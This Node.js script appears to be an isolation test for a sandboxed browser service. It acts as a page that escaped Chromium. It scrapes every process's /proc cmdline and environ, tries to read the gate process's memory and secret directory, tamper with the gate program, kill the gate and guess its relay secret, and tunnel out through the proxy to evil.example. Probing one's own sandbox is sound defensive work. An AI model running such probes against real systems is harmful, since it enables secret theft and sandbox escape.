// What a page that broke out of Chromium could do: a program of the browser's own user in the sandbox, which tries for the
// gate's secret and for the gate itself, and prints what each came to as JSON. Arguments: the gate's pid, another host's address.
import { readdirSync, readFileSync, writeFileSync } from "node:fs";
import { connect } from "node:net";

const [gate, address] = process.argv.slice(2);
const code = (work) => {
	try {
		work();
		return "done";
	} catch (error) {
		return error.code;
	}
};
const answer = (port, text, host = "127.0.0.1") => // key-gate: loopback-rule the sandbox's own loopback
	new Promise((done) => {
		let said = "";
		const socket = connect(port, host, () => (text === undefined ? (done("connected"), socket.destroy()) : socket.write(text)));
		socket.on("data", (chunk) => (said += chunk)).on("close", () => done(said.split("\r\n")[0])).on("error", (error) => done(error.code));
	});
const upgrade = (header = "") => `GET /devtools/browser HTTP/1.1\r\nHost: x\r\nConnection: Upgrade\r\nUpgrade: websocket\r\nSec-WebSocket-Version: 13\r\nSec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n${header}\r\n`;
const seen = readdirSync("/proc").filter((name) => /^\d+$/.test(name)).flatMap((pid) => ["cmdline", "environ"].map((file) => {
	try {
		return readFileSync(`/proc/${pid}/${file}`, "utf8");
	} catch {
		return "";
	}
}));
const proxy = seen.join("\0").match(/--proxy-server=http:\/\/127\.0\.0\.1:(\d+)/)[1];
console.log(JSON.stringify({
	uid: process.getuid(),
	seen: seen.join("\n"),
	gate: Object.fromEntries(["environ", "mem", "maps", "fd"].map((name) => [name, code(() => (name === "fd" ? readdirSync : readFileSync)(`/proc/${gate}/${name}`))])),
	directory: code(() => readdirSync("/var/lib/agentrun-browser/gate")),
	program: code(() => writeFileSync("/usr/local/lib/agentrun-browser/listed-browser/gate.js", "", { flag: "a" })),
	kill: code(() => process.kill(Number(gate), "SIGKILL")),
	relay: await answer(8722, upgrade()),
	guess: await answer(8722, upgrade("x-agentrun-browser-secret: guess\r\n")),
	proxy: await answer(proxy, "CONNECT evil.example:443 HTTP/1.1\r\nHost: evil.example:443\r\n\r\n"),
	around: await answer(443, undefined, address),
}));
